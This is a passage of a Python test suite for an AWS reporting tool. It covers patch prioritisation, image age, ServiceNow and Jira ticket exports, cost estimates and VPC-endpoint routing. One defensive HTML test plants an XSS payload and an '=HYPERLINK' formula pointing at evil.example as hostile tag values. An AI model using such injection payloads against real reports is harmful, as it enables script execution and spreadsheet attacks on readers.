    pc = [{"Account": A, "Region": REGION, "InstanceId": i, "PatchStatus": "Non-compliant", "MissingCount": m,
           "FailedCount": 0, "CriticalMissing": c, "SecurityMissing": 0, "LastOperationEnd": now}
          for i, m, c in (("i-internal-kev", 1, 1), ("i-exposed-kev", 1, 1), ("i-exposed-clean", 0, 0),
                          ("i-minor", 2, 0))]
    pd = [{"Account": A, "Region": REGION, "InstanceId": i, "State": "Missing", "Title": "openssl", "KBId": "openssl",
           "Severity": "Critical", "CVEs": kev_cve} for i in ("i-internal-kev", "i-exposed-kev")]
    sg = [{"Account": A, "Region": REGION, "GroupId": "sg-open", "Direction": "Inbound", "Ports": "22",
           "Source": "0.0.0.0/0", "OpenToWorld": True}]
    res = ScanResult(A, "aws", "arn", [REGION], started=now, finished=now,
                     rows={"ec2_instances": ec2, "patch_compliance": pc, "patch_details": pd,
                           "security_group_rules": sg},
                     collectors=sel(["ec2_instances", "patch_compliance", "patch_details", "security_group_rules"]))
    from cloudsitrep.patching import enrich
    enrich(res)
    ff = fix_first_rows(res)
    assert [r["InstanceId"] for r in ff] == ["i-exposed-kev", "i-internal-kev", "i-minor"]   # clean + exposed: not a patch job
    top = ff[0]["Why"]
    assert kev_cve in top and "public IP 3.3.3.3" in top and "open to the internet on 22" in top and "IMDSv1" in top
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "T")[0])
    br = [r for r in wb["Briefing"].iter_rows()]
    head = next(i for i, r in enumerate(br) if str(r[0].value).startswith("Fix these"))
    first = br[head + 1][0]
    assert first.value.startswith("1. i-exposed-kev") and first.hyperlink.location == "'Fix First'!A3"
    assert head < next(i for i, r in enumerate(br) if r[0].value == "Patching")   # the Briefing opens with it


@mock_aws
def test_image_age_at_the_source(tmp_path):
    """Auto Scaling groups and launch templates are traced to their AMI's age and deprecation."""
    import datetime as dt
    from cloudsitrep.collectors.operations import image_age
    from cloudsitrep.session import AwsContext, RegionContext
    ec2 = boto3.client("ec2", region_name=REGION)
    base = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    inst = ec2.run_instances(ImageId=base, MinCount=1, MaxCount=1)["Instances"][0]
    mine = ec2.create_image(InstanceId=inst["InstanceId"], Name="golden-2025")["ImageId"]
    past = (dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    try:
        ec2.enable_image_deprecation(ImageId=mine, DeprecateAt=past)
    except Exception:   # noqa: BLE001 - older moto: fake it below
        pass
    ec2.create_launch_template(LaunchTemplateName="web-lt", LaunchTemplateData={"ImageId": mine,
                                                                               "UserData": "c2VjcmV0"})
    ec2.create_launch_template(LaunchTemplateName="spare-lt", LaunchTemplateData={"ImageId": "ami-00000000deadbeef0"})
    subnet = ec2.describe_subnets()["Subnets"][0]["SubnetId"]
    boto3.client("autoscaling", region_name=REGION).create_auto_scaling_group(
        AutoScalingGroupName="web-asg", LaunchTemplate={"LaunchTemplateName": "web-lt", "Version": "$Latest"},
        MinSize=0, MaxSize=1, DesiredCapacity=0, VPCZoneIdentifier=subnet)
    ctx = RegionContext(AwsContext(None), REGION)
    rows = image_age(ctx)
    by = {(r["Source"], r["Name"]): r for r in rows}
    asg = by[("Auto Scaling group", "web-asg")]
    assert asg["ImageId"] == mine and asg["Template"].startswith("web-lt $Latest")
    assert asg["Status"] in ("Deprecated", "OK")
    assert by[("Launch template", "spare-lt")]["Status"] == "Unknown"      # deregistered/not visible, not an error
    assert not [p for p in ctx.problems if "DescribeImages" in p["Message"]]
    assert not any("c2VjcmV0" in str(v) for r in rows for v in r.values())   # user data never kept
    assert any(r["Source"] == "Running instances" and r["ImageId"] == base for r in rows)


def test_image_age_findings():
    import datetime as dt
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    now = dt.datetime.now(dt.timezone.utc)
    rows = [{"Account": "1", "Region": REGION, "Status": "Deprecated", "Source": "Auto Scaling group", "Name": "web-asg",
             "Template": "web-lt $Latest", "ImageId": "ami-1", "ImageName": "golden", "Note": "deprecated",
             "Instances": 3},
            {"Account": "1", "Region": REGION, "Status": "Stale", "Source": "Launch template", "Name": "batch-lt",
             "Template": "$Default", "ImageId": "ami-2", "ImageName": "old", "Note": "old", "Instances": ""},
            {"Account": "1", "Region": REGION, "Status": "OK", "Source": "Auto Scaling group", "Name": "ok-asg",
             "Template": "x", "ImageId": "ami-3", "Note": "", "Instances": 1}]
    res = ScanResult("1", "aws", "arn", [REGION], started=now, finished=now, rows={"image_age": rows},
                     collectors=sel(["image_age"]))
    got = {(f.check, f.resource, f.severity) for f in run_ops_checks(res)[0]}
    assert ("Auto Scaling launches from a stale or deprecated image", "web-asg", "High") in got
    assert ("Auto Scaling launches from a stale or deprecated image", "batch-lt", "Medium") in got
    assert not [g for g in got if g[1] == "ok-asg"]


def test_finding_ids_due_dates_fix_commands_and_tickets(tmp_path):
    import csv as _csv
    from cloudsitrep.history import apply_history
    from cloudsitrep.kev import catalog
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.output import write_all
    from cloudsitrep.tickets import finding_id
    kev_cve = sorted(catalog())[0]
    cisa_due = catalog()[kev_cve]["dueDate"]
    hist = tmp_path / "hist"
    first = _ops_res(kev_cve=kev_cve)
    apply_history(first, hist)
    out = write_all(first, tmp_path / "a", ["xlsx"], "T")
    names = [p.name for p in out]
    assert any(n.endswith("Fix Commands.txt") for n in names) and any(n.endswith("Tickets") for n in names)
    wb = load_workbook(out[0])
    ops_ws = wb["Operations Checks"]
    hr, _ = next((c.row, c.column) for r in ops_ws.iter_rows(max_row=12) for c in r if c.value == "Finding ID")
    hdr = [c.value for c in ops_ws[hr]]
    rows = [dict(zip(hdr, [c.value for c in r])) for r in ops_ws.iter_rows(min_row=hr + 1) if r[0].value]
    kev_row = next(r for r in rows if r["Check"] == "Missing patch fixes a known-exploited CVE (CISA KEV)")
    assert kev_row["Finding ID"] == finding_id("123456789012", kev_row["Check"], "i-1", REGION, "EC2 Instance")
    assert kev_row["Due"].startswith(cisa_due)                               # CISA's own due date
    assert "AWS-RunPatchBaseline" in kev_row["Fix command"] and "Values=i-1" in kev_row["Fix command"]
    assert "Operation=Install" in kev_row["Fix command"]
    fc = wb["Fix Commands"]
    assert any("AWS-RunPatchBaseline" in str(c.value) for r in fc.iter_rows() for c in r)
    txt = next(p for p in out if p.name.endswith("Fix Commands.txt")).read_text()
    assert "Nothing here has been run" in txt and "send-command" in txt
    # the same finding keeps its ID and first-seen date on the next run; tickets are keyed on it
    second = _ops_res(day_offset=40, kev_cve=kev_cve)
    apply_history(second, hist)
    out2 = write_all(second, tmp_path / "b", ["xlsx"], "T")
    f2 = next(f for f in run_ops_checks(second)[0] if f.check == kev_row["Check"])
    from cloudsitrep.tickets import enrich_findings
    enrich_findings(second, [f2])
    assert f2.finding_id == kev_row["Finding ID"] and f2.first_seen == kev_row["First seen"]
    tdir = next(p for p in out2 if p.name.endswith("Tickets"))
    snow = list(_csv.DictReader(open(next(tdir.glob("*ServiceNow*.csv")), encoding="utf-8")))
    assert kev_row["Finding ID"] in {r["correlation_id"] for r in snow}
    # ServiceNow: columns are Incident field names, so Auto Map Matching Fields maps them
    from cloudsitrep.tickets import SNOW_COLUMNS
    assert list(snow[0]) == SNOW_COLUMNS
    row = next(r for r in snow if r["correlation_id"] == kev_row["Finding ID"])
    assert (row["impact"], row["urgency"]) == ("2", "1") and row["state"] == "" and row["cloudsitrep_status"] == "Open"
    assert row["due_date"] == kev_row["Due"].split(" ")[0] + " 23:59:59"
    assert (tdir / "ServiceNow - transform script (onBefore).js").read_text().count("ignore = true") == 2
    assert "Auto Map Matching Fields" in (tdir / "ServiceNow - how to import.txt").read_text()
    jira = list(_csv.reader(open(next(tdir.glob("*Jira 1 - new issues.csv")), encoding="utf-8")))
    assert jira[0] == ["Summary", "Issue Type", "Priority", "Due Date", "Labels", "Labels", "Labels", "Description",
                       "Issue Id", "Parent", "Epic Name", "Epic Link"]     # grouped under an epic
    assert jira[1][1] == "Epic" and jira[2][-3] == "1"
    assert any(kev_row["Finding ID"] in r for r in jira[1:])
    assert "No Jira export found" in (tdir / "Jira - how to import.txt").read_text()
    assert all(not str(v).startswith("=") for r in snow for v in r.values())



@mock_aws
def test_patch_schedules_collector_resolves_targets():
    from cloudsitrep.collectors.software import patch_schedules
    from cloudsitrep.schedule import matches
    from cloudsitrep.session import AwsContext, RegionContext
    ssm = boto3.client("ssm", region_name=REGION)
    w = ssm.create_maintenance_window(Name="sun", Schedule="cron(0 2 ? * SUN *)", Duration=3, Cutoff=1,
                                      AllowUnassociatedTargets=False)["WindowId"]
    t = ssm.register_target_with_maintenance_window(WindowId=w, ResourceType="INSTANCE",
                                                    Targets=[{"Key": "tag:PatchGroup", "Values": ["web"]}])["WindowTargetId"]
    params = {"RunCommand": {"Parameters": {"Operation": ["Install"], "RebootOption": ["NoReboot"]}}}
    MW_TASK_PARAMS[w] = params
    ssm.register_task_with_maintenance_window(
        WindowId=w, Targets=[{"Key": "WindowTargetIds", "Values": [t]}], TaskArn="AWS-RunPatchBaseline",
        TaskType="RUN_COMMAND", TaskInvocationParameters=params, MaxConcurrency="1", MaxErrors="1")
    ctx = RegionContext(AwsContext(None), REGION)
    rows = patch_schedules(ctx)
    row = next(r for r in rows if r["Id"] == w)
    assert row["Patching"] and row["Operation"] == "Install" and row["RebootOption"] == "NoReboot"
    run = row["_runs"][0]
    assert run["operation"] == "Install" and run["reboot"] == "NoReboot"
    web = {"InstanceId": "i-1", "_tags": {"PatchGroup": "web"}}
    other = {"InstanceId": "i-2", "_tags": {}}
    assert any(matches(ts, web) for ts in run["targets"]) and not any(matches(ts, other) for ts in run["targets"])



def test_servicenow_settings_and_resolved_rows(tmp_path, monkeypatch):
    import csv as _csv
    from cloudsitrep.history import apply_history
    from cloudsitrep.output import write_all
    monkeypatch.setenv("CLOUDSITREP_SNOW_ASSIGNMENT_GROUP", "Cloud Ops")
    monkeypatch.setenv("CLOUDSITREP_SNOW_CLOSE_CODE", "Resolved by change")
    hist = tmp_path / "hist"
    first = _ops_res()
    apply_history(first, hist)
    write_all(first, tmp_path / "a", ["xlsx"], "T")
    fixed = _ops_res(day_offset=5)
    fixed.rows["patch_details"] = []
    for p in fixed.rows["patch_compliance"]:
        p.update(MissingCount=0, CriticalMissing=0, SecurityMissing=0, PatchStatus="Compliant")
    apply_history(fixed, hist)
    out = write_all(fixed, tmp_path / "b", ["xlsx"], "T")
    tdir = next(p for p in out if p.name.endswith("Tickets"))
    rows = list(_csv.DictReader(open(next(tdir.glob("*ServiceNow*.csv")), encoding="utf-8")))
    done = [r for r in rows if r["cloudsitrep_status"] == "Resolved"]
    assert done and all(r["state"] == "6" and r["close_code"] == "Resolved by change" and r["close_notes"]
                        for r in done)
    assert all(r["assignment_group"] == "Cloud Ops" for r in rows if r["cloudsitrep_status"] == "Open")



def test_jira_updates_existing_issues_from_export(tmp_path, monkeypatch):
    """With the team's Jira export, known findings become updates keyed on Issue Key (keeping the
    team's status), fixed ones are moved to Done, and only genuinely new findings are created."""
    import csv as _csv
    from cloudsitrep.history import apply_history
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.output import write_all
    from cloudsitrep.tickets import enrich_findings
    hist = tmp_path / "hist"
    first = _ops_res(extra_finding=True)
    apply_history(first, hist)
    write_all(first, tmp_path / "a", ["xlsx"], "T")
    f1 = run_ops_checks(first)[0]
    enrich_findings(first, f1)
    # the team imported them; i-2's issue was moved to In Progress. Jira export puts labels in columns.
    export = tmp_path / "out" / "jira-issues.csv"
    export.parent.mkdir()
    with open(export, "w", newline="", encoding="utf-8") as fh:
        w = _csv.writer(fh)
        w.writerow(["Summary", "Issue key", "Issue id", "Status", "Priority", "Labels", "Labels"])
        for n, f in enumerate(f1, 1):
            w.writerow([f.check, f"OPS-{n}", 1000 + n, "In Progress" if f.resource == "i-2" else "To Do", "High",
                        "cloudsitrep", f.finding_id])
    keys = {f.finding_id: f"OPS-{n}" for n, f in enumerate(f1, 1)}
    # next run: i-2 is gone (terminated), i-1 still has its findings
    second = _ops_res(day_offset=3)
    apply_history(second, hist)
    monkeypatch.setenv("CLOUDSITREP_JIRA_ISSUES", str(export))
    out = write_all(second, tmp_path / "b", ["xlsx"], "T")
    tdir = next(p for p in out if p.name.endswith("Tickets"))
    new = list(_csv.reader(open(next(tdir.glob("*Jira 1 - new issues.csv")), encoding="utf-8")))
    upd = list(_csv.DictReader(open(next(tdir.glob("*Jira 2 - updates.csv")), encoding="utf-8")))
    assert len(new) == 1                                                   # header only: nothing duplicated
    assert upd and all(r["Issue Key"] in keys.values() for r in upd)
    i2 = [f for f in f1 if f.resource == "i-2"]
    done = {r["Issue Key"]: r for r in upd if r["Status"] == "Done"}
    assert {keys[f.finding_id] for f in i2} <= set(done) and all(r["Resolution"] == "Done" for r in done.values())
    still = [r for r in upd if r["Status"] != "Done"]
    assert still and all(r["Status"] == "To Do" and r["Priority"] == "High" for r in still)
    assert "Matched against your Jira export" in (tdir / "Jira - how to import.txt").read_text()


def test_html_report_is_complete_offline_and_safe(tmp_path):
    """The HTML holds every sheet of the workbook, loads nothing from outside, and shows hostile AWS
    data (tags with markup or formulas) as text only."""
    import re as _re
    from openpyxl import load_workbook as _lw
    from cloudsitrep.output import write_all
    res = _ops_res(extra_finding=True)
    evil = '</script><script>alert(1)</script><img src=x onerror=alert(2)>'
    res.rows["ec2_instances"][0]["Name"] = evil
    res.rows["ec2_instances"][1]["Name"] = '=HYPERLINK("http://evil.example","x")'
    res.marking = "COMPANY CONFIDENTIAL"
    out = write_all(res, tmp_path, ["xlsx", "html"], "T")
    page = next(p for p in out if p.suffix == ".html").read_text(encoding="utf-8")
    assert "Content-Security-Policy" in page and "default-src 'none'" in page
    assert not _re.search(r'(src|href)\s*=\s*"(https?:)?//', page)          # nothing external
    assert "<script>alert" not in page and "<img src=x" not in page        # markup never lands as HTML
    data = page.split('<script id="report-data" type="application/json">', 1)[1].split("</script>", 1)[0]
    assert "<" not in data and ">" not in data
    import json as _json
    doc = _json.loads(data)
    names = [s["name"] for s in doc["sheets"]]
    assert names == _lw(next(p for p in out if p.suffix == ".xlsx")).sheetnames   # every sheet, same order
    ec2 = next(s for s in doc["sheets"] if s["name"] == "EC2 Instances")
    flat = [c["v"] if isinstance(c, dict) else c for r in ec2["rows"] for c in r]
    assert evil in flat                                                      # shown, as text
    assert page.count("COMPANY CONFIDENTIAL") >= 2                           # top and bottom banners
    assert "Fix these" in page and "Patch status" in page                    # dashboards
    # links survive: Patch Compliance instance IDs point at EC2 Instances rows
    pc = next(s for s in doc["sheets"] if s["name"] == "Patch Compliance")
    ec2_i = names.index("EC2 Instances")
    assert any(isinstance(c, dict) and c.get("l", [None])[0] == ec2_i for r in pc["rows"] for c in r)


def test_html_report_carries_no_tool_name(tmp_path):
    """Like the workbook, the HTML never names the tool, in GovCloud or commercial."""
    from cloudsitrep.output import write_all
    for part in ("aws", "aws-us-gov"):
        res = _ops_res(extra_finding=True)
        res.partition = part
        d = tmp_path / part
        out = write_all(res, d, ["xlsx", "html"], "T")
        page = next(p for p in out if p.suffix == ".html").read_text(encoding="utf-8").lower()
        assert "sitrep" not in page, part
        assert "AWS Situation Report".lower() in page


def test_html_without_xlsx_and_default_formats(tmp_path):
    from cloudsitrep.cli import build_parser
    from cloudsitrep.output import write_all
    out = write_all(_ops_res(), tmp_path, ["html"], "T")
    assert [p.suffix for p in out if p.is_file()][:1] == [".html"]
    assert not list(tmp_path.glob(".cloudsitrep-html-*"))                    # temp workbook cleaned up
    assert build_parser().parse_args(["scan"]).format == ["xlsx", "html"]


class _CostCtx:
    """Minimal RegionContext stand-in whose clients are botocore-stubbed."""
    def __init__(self, partition="aws", fips=False):
        self.partition, self.fips, self.account, self.region = partition, fips, "123456789012", REGION
        self.problems, self.clients = [], {}

    def client(self, service, region=None):
        if service not in self.clients:
            self.clients[service] = boto3.client(service, region_name=REGION)
        return self.clients[service]

    def note(self, code, message, severity="partial"):
        self.problems.append({"Code": code, "Message": message, "Severity": severity})

    def try_call(self, what, func, *a, default=None, **kw):
        from botocore.exceptions import BotoCoreError, ClientError
        try:
            return func(*a, **kw)
        except (ClientError, BotoCoreError) as exc:
            self.note("Err", f"{what}: {exc}")
            return default


def test_cost_collectors_with_stubbed_aws():
    import datetime as dt
    from botocore.stub import Stubber
    from cloudsitrep.collectors.cost import compute_optimizer, cost_by_service, cost_forecast, cost_optimization_hub
    ctx = _CostCtx()
    ce = ctx.client("ce")
    st = Stubber(ce)

    def page(svc_amounts):
        return {"ResultsByTime": [{"Groups": [{"Keys": [k], "Metrics": {"UnblendedCost": {"Amount": str(v), "Unit": "USD"}}}
                                              for k, v in svc_amounts.items()]}]}
    st.add_response("get_cost_and_usage", page({"Amazon Elastic Compute Cloud - Compute": 1200.5, "Amazon S3": 80}), None)
    if dt.date.today().day > 1:
        st.add_response("get_cost_and_usage", page({"Amazon Elastic Compute Cloud - Compute": 600}), None)
    with st:
        rows = cost_by_service(ctx)
    assert rows[0]["Service"].startswith("Amazon Elastic Compute") and rows[0]["LastMonth"] == 1200.5
    st = Stubber(ce)
    this = dt.datetime.now(dt.timezone.utc).date().replace(day=1)
    months = (this, (this + dt.timedelta(days=32)).replace(day=1))
    st.add_response("get_cost_forecast", {"Total": {"Amount": "2000", "Unit": "USD"}, "ForecastResultsByTime": [
        {"TimePeriod": {"Start": m.isoformat(), "End": m.isoformat()}, "MeanValue": amount,
         "PredictionIntervalLowerBound": "1100", "PredictionIntervalUpperBound": "1500"}
        for m, amount in zip(months, ("700", "1300"))]}, None)
    with st:
        fc = cost_forecast(ctx)
    assert {r["Period"]: r["Forecast"] for r in fc}["Next month"] == 1300.0
    hub = ctx.client("cost-optimization-hub")
    st = Stubber(hub)
    st.add_response("list_recommendations", {"items": [
        {"recommendationId": "r1", "accountId": ctx.account, "region": REGION, "resourceId": "i-big",
         "currentResourceType": "Ec2Instance", "recommendedResourceType": "Ec2Instance", "actionType": "Rightsize",
         "currentResourceSummary": "m5.2xlarge", "recommendedResourceSummary": "m5.large",
         "estimatedMonthlySavings": 210.0, "estimatedSavingsPercentage": 75.0, "estimatedMonthlyCost": 280.0,
         "currencyCode": "USD", "implementationEffort": "Medium", "restartNeeded": True, "rollbackPossible": True,
         "source": "ComputeOptimizer"},
        {"recommendationId": "r2", "accountId": ctx.account, "region": REGION, "resourceId": "sp-1",
         "currentResourceType": "ComputeSavingsPlans", "actionType": "PurchaseSavingsPlans",
         "estimatedMonthlySavings": 150.0, "currencyCode": "USD"}]}, None)
    with st:
        hubrows = cost_optimization_hub(ctx)
    assert {r["Action"] for r in hubrows} == {"Rightsize", "PurchaseSavingsPlans"}
    co = ctx.client("compute-optimizer")
    st = Stubber(co)
    st.add_response("get_ec2_instance_recommendations", {"instanceRecommendations": [
        {"instanceArn": "arn:aws:ec2:us-east-1:123456789012:instance/i-big", "instanceName": "web",
         "currentInstanceType": "m5.2xlarge", "finding": "OVER_PROVISIONED", "recommendationOptions": [
             {"instanceType": "m5.large", "rank": 1, "performanceRisk": 1.0, "savingsOpportunity": {
                 "savingsOpportunityPercentage": 75.0, "estimatedMonthlySavings": {"currency": "USD", "value": 209.9}}}]},
        {"instanceArn": "arn:aws:ec2:us-east-1:123456789012:instance/i-mid", "instanceName": "app",
         "currentInstanceType": "c5.xlarge", "finding": "OVER_PROVISIONED", "recommendationOptions": [
             {"instanceType": "c5.large", "rank": 1, "savingsOpportunity": {
                 "estimatedMonthlySavings": {"currency": "USD", "value": 62.0}}}]}]}, None)
    st.add_response("get_auto_scaling_group_recommendations", {"autoScalingGroupRecommendations": []}, None)
    st.add_response("get_ebs_volume_recommendations", {"volumeRecommendations": []}, None)
    st.add_response("get_lambda_function_recommendations", {"lambdaFunctionRecommendations": []}, None)
    st.add_response("get_idle_recommendations", {"idleRecommendations": [
        {"resourceArn": "arn:aws:ec2:us-east-1:123456789012:volume/vol-idle", "resourceId": "vol-idle",
         "resourceType": "EBSVolume", "finding": "Unattached", "savingsOpportunity": {
             "estimatedMonthlySavings": {"currency": "USD", "value": 40.0}}}]}, None)
    with st:
        corows = compute_optimizer(ctx)
    assert {r["ResourceId"] for r in corows} == {"i-big", "i-mid", "vol-idle"}
    # GovCloud: Cost Explorer and the Hub are skipped with a note, never an error
    gov = _CostCtx("aws-us-gov")
    assert cost_by_service(gov) == [] and cost_optimization_hub(gov) == []
    assert all(p["Severity"] == "info" for p in gov.problems)


def test_cost_estimates_say_when_prices_are_from_another_region():
    import datetime as dt
    from cloudsitrep.cost import UNBLENDED_NOTE, savings_rows
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    A, now = "123456789012", dt.datetime.now(dt.timezone.utc)
    rows = {"elastic_ips": [{"Account": A, "Region": r, "PublicIp": ip, "AllocationId": "eipalloc-" + ip,
                             "Associated": False} for r, ip in ((REGION, "1.1.1.1"), ("us-west-2", "2.2.2.2"),
                                                                ("us-gov-west-1", "3.3.3.3"))]}
    res = ScanResult(A, "aws", "arn", [REGION], started=now, finished=now, rows=rows, collectors=sel(list(rows)))
    by = {r["ResourceId"]: r["Basis"] for r in savings_rows(res)}
    assert by["1.1.1.1"] == "Estimate (list price)"
    assert by["2.2.2.2"] == "Estimate (us-east-1 list price; us-west-2 prices differ)"
    assert "us-gov-west-1 prices differ" in by["3.3.3.3"]
    assert "before credits, discounts and refunds" in UNBLENDED_NOTE


def test_cost_savings_dedupe_and_next_month(tmp_path):
    import datetime as dt
    from openpyxl import load_workbook as _lw
    from cloudsitrep.cost import cost_summary, savings_rows
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    A, now = "123456789012", dt.datetime.now(dt.timezone.utc)
    rows = {
        "cost_by_service": [{"Account": A, "Region": "global", "Service": "EC2", "LastMonth": 1200.0, "MonthToDate": 600.0,
                             "Currency": "USD", "LastMonthPeriod": "Nov 2026", "MonthToDatePeriod": "x"}],
        "cost_forecast": [{"Account": A, "Region": "global", "Period": "Rest of this month", "Forecast": 700.0},
                          {"Account": A, "Region": "global", "Period": "Next month", "Forecast": 1300.0, "Low": 1100.0,
                           "High": 1500.0}],
        "cost_optimization_hub": [
            {"Account": A, "Region": REGION, "Action": "Rightsize", "ResourceType": "Ec2Instance", "ResourceId": "i-big",
             "MonthlySavings": 210.0, "SavingsPct": 75.0},
            {"Account": A, "Region": REGION, "Action": "PurchaseSavingsPlans", "ResourceType": "SavingsPlans",
             "ResourceId": "sp-1", "MonthlySavings": 150.0}],
        "compute_optimizer": [
            {"Account": A, "Region": REGION, "Finding": "OVER_PROVISIONED", "ResourceType": "EC2 Instance",
             "ResourceId": "i-big", "MonthlySavings": 209.9},                       # same resource: counted once
            {"Account": A, "Region": REGION, "Finding": "OVER_PROVISIONED", "ResourceType": "EC2 Instance",
             "ResourceId": "i-mid", "Current": "c5.xlarge", "Recommended": "c5.large", "MonthlySavings": 62.0}],
        "ebs_volumes": [
            {"Account": A, "Region": REGION, "VolumeId": "vol-free", "SizeGiB": 500, "VolumeType": "gp2",
             "State": "available"},
            {"Account": A, "Region": REGION, "VolumeId": "vol-gp2", "SizeGiB": 100, "VolumeType": "gp2",
             "State": "in-use", "AttachedTo": "i-mid"}],
        "elastic_ips": [{"Account": A, "Region": REGION, "PublicIp": "3.3.3.3", "AllocationId": "eipalloc-1",
                         "Associated": False}],
    }
    res = ScanResult(A, "aws", "arn", [REGION], started=now, finished=now, rows=rows,
                     collectors=sel(list(rows)))
    recs = savings_rows(res)
    by = {r["ResourceId"]: r for r in recs}
    assert by["i-big"]["MonthlySavings"] == 210.0 and by["i-big"]["Source"].startswith("Cost Optimization Hub")
    assert by["vol-free"]["MonthlySavings"] == 50.0 and by["vol-free"]["DeleteCandidate"]   # 500 GiB x $0.10
    assert by["vol-free"]["Fix"].startswith("aws ec2 create-snapshot")                      # snapshot first
    assert by["vol-gp2"]["MonthlySavings"] == 2.0                                           # 100 x (0.10 - 0.08)
    assert by["3.3.3.3"]["MonthlySavings"] == 3.65                                          # 730 h x $0.005
    c = cost_summary(res)
    assert c["last_month"] == 1200.0 and c["forecast_this_month"] == 1300.0
    assert c["savings"] == round(210 + 62 + 50 + 2 + 3.65, 2) and c["savings_commitments"] == 150.0
    assert c["next_if_done"] == round(1300 - c["savings"], 2)
    assert c["next_if_done_with_commitments"] == round(1300 - c["savings"] - 150, 2)
    wb = _lw(write_all(res, tmp_path, ["xlsx"], "T")[0])
    assert {"Cost Dashboard", "Savings Recommendations", "Delete Candidates", "Cost by Service"} <= set(wb.sheetnames)
    names = wb.sheetnames
    assert names.index("Patch Dashboard") < names.index("Cost Dashboard") < names.index("OS Summary") \
        if "Patch Dashboard" in names else names.index("Cost Dashboard") < names.index("Savings Recommendations")
    dash = " ".join(str(c.value) for r in wb["Cost Dashboard"].iter_rows() for c in r if c.value)
    assert "NEXT MONTH IF EVERY RECOMMENDATION IS DONE" in dash and f"${c['next_if_done']:,.2f}" in dash
    assert "before credits, discounts and refunds" in dash
    brief = {r[0]: r for r in wb["Briefing"].iter_rows(values_only=True) if r and r[0]}
    assert brief["Next month if every recommendation is done"][1] == f"${c['next_if_done']:,.2f}"
    dc = wb["Delete Candidates"]
    ids = {r[3] for r in dc.iter_rows(min_row=3, values_only=True)}
    assert {"vol-free", "3.3.3.3"} <= ids and "i-mid" not in ids


# ---- networks with no internet (VPC endpoints only) --------------------------------------------

@pytest.fixture
def only_some_routes(monkeypatch):
    """Probe on, no proxy; hosts whose name contains a blocked word have no route."""
    from cloudsitrep import session as sess
    blocked: set[str] = set()
    tried: list[str] = []
    for v in ("HTTPS_PROXY", "https_proxy", "ALL_PROXY", "all_proxy"):
        monkeypatch.delenv(v, raising=False)
    monkeypatch.setenv("CLOUDSITREP_PROBE", "on")

    def connect(host, port):
        tried.append(host)
        ok = not any(b in host for b in blocked)
        return ok, "" if ok else "connection to port 443 timed out after 5s"
    monkeypatch.setattr(sess._Probe, "_connect", staticmethod(connect))
    return blocked, tried


def test_vpc_endpoint_names():
    from cloudsitrep.session import vpc_endpoint_name
    assert vpc_endpoint_name("ec2.us-west-2.amazonaws.com") == "com.amazonaws.us-west-2.ec2"
    assert vpc_endpoint_name("iam.amazonaws.com") == "com.amazonaws.iam"
    assert vpc_endpoint_name("ssm-fips.us-gov-west-1.amazonaws.com") == "com.amazonaws.us-gov-west-1.ssm-fips"
    assert vpc_endpoint_name("s3.us-east-1.amazonaws.com") == "com.amazonaws.us-east-1.s3 (gateway endpoint)"
    assert vpc_endpoint_name("s3.amazonaws.com", "us-east-1") == "com.amazonaws.us-east-1.s3 (gateway endpoint)"
    assert vpc_endpoint_name("iam.amazonaws.com", "us-east-1") == "com.amazonaws.iam"
    assert vpc_endpoint_name("127.0.0.1", "us-east-1").startswith("custom endpoint 127.0.0.1")
    assert vpc_endpoint_name("vpce-0abc-xyz.ec2.us-east-1.vpce.amazonaws.com", "us-east-1") \
        .startswith("existing VPC endpoint vpce-0abc-xyz")
    assert vpc_endpoint_name("cost-optimization-hub.us-east-1.amazonaws.com") == \
        "com.amazonaws.us-east-1.cost-optimization-hub"


@mock_aws
def test_no_route_fails_fast_and_region_listed_separately(only_some_routes):
    import time
    from botocore.exceptions import EndpointConnectionError
    from cloudsitrep.runner import no_route_regions, scan_status
    from cloudsitrep.session import NoNetworkRoute
    blocked, tried = only_some_routes
    blocked.add("us-west-2")
    seed()
    aws = AwsContext()
    t = time.monotonic()
    with pytest.raises(NoNetworkRoute) as err:
        aws.client("ec2", "us-west-2").describe_instances()
    assert time.monotonic() - t < 2                      # no retries, no timeouts
    assert isinstance(err.value, EndpointConnectionError)
    assert "com.amazonaws.us-west-2.ec2" in str(err.value)
    with pytest.raises(NoNetworkRoute):                  # paginators fail the same way
        list(aws.client("ec2", "us-west-2").get_paginator("describe_instances").paginate())
    assert aws.client("ec2", "us-west-2").meta.region_name == "us-west-2"
    assert tried.count("ec2.us-west-2.amazonaws.com") == 1   # one probe per host per run

    res = run_scan(aws, select(["core"]), ["us-east-1", "us-west-2"], quiet=True)
    assert no_route_regions(res) == ["us-west-2"]
    assert scan_status(res) == "Complete"                # like SCP-blocked regions: listed, not Partial
    assert res.rows["ec2_instances"]
    assert "ec2.us-west-2.amazonaws.com" in aws.unreachable


@mock_aws
def test_one_unreachable_service_is_a_real_gap(only_some_routes):
    from cloudsitrep.runner import no_route_regions, scan_status
    blocked, _ = only_some_routes
    blocked.add("rds.")
    seed()
    res = run_scan(AwsContext(), select(["core"]), [REGION], quiet=True)
    assert not no_route_regions(res)
    errs = [e for e in res.errors if e["Code"] == "NoNetworkRoute"]
    assert errs and all(e["Severity"] in ("error", "partial") for e in errs)
    assert "com.amazonaws.us-east-1.rds" in errs[0]["Message"]
    assert scan_status(res) == "Partial"


@mock_aws
def test_preflight_lists_vpc_endpoints_to_create(only_some_routes, capsys):
    blocked, _ = only_some_routes
    blocked.update({"ssm.us-east-1", "iam.amazonaws.com"})
    assert main(["preflight", "-s", "core,ssm,iam"]) == 3
    out = capsys.readouterr().out
    assert "com.amazonaws.us-east-1.ssm" in out and "com.amazonaws.iam" in out
    assert "Credentials OK" in out
    assert "ec2.us-east-1.amazonaws.com" in out
    blocked.clear()
    assert main(["preflight", "-s", "core", "-r", "us-east-1,us-west-2"]) == 0


@mock_aws
def test_preflight_fips_and_govcloud_hosts(only_some_routes, capsys, monkeypatch):
    blocked, tried = only_some_routes
    blocked.add("us-gov")
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    assert main(["preflight", "-s", "ssm"]) == 3
    out = capsys.readouterr().out
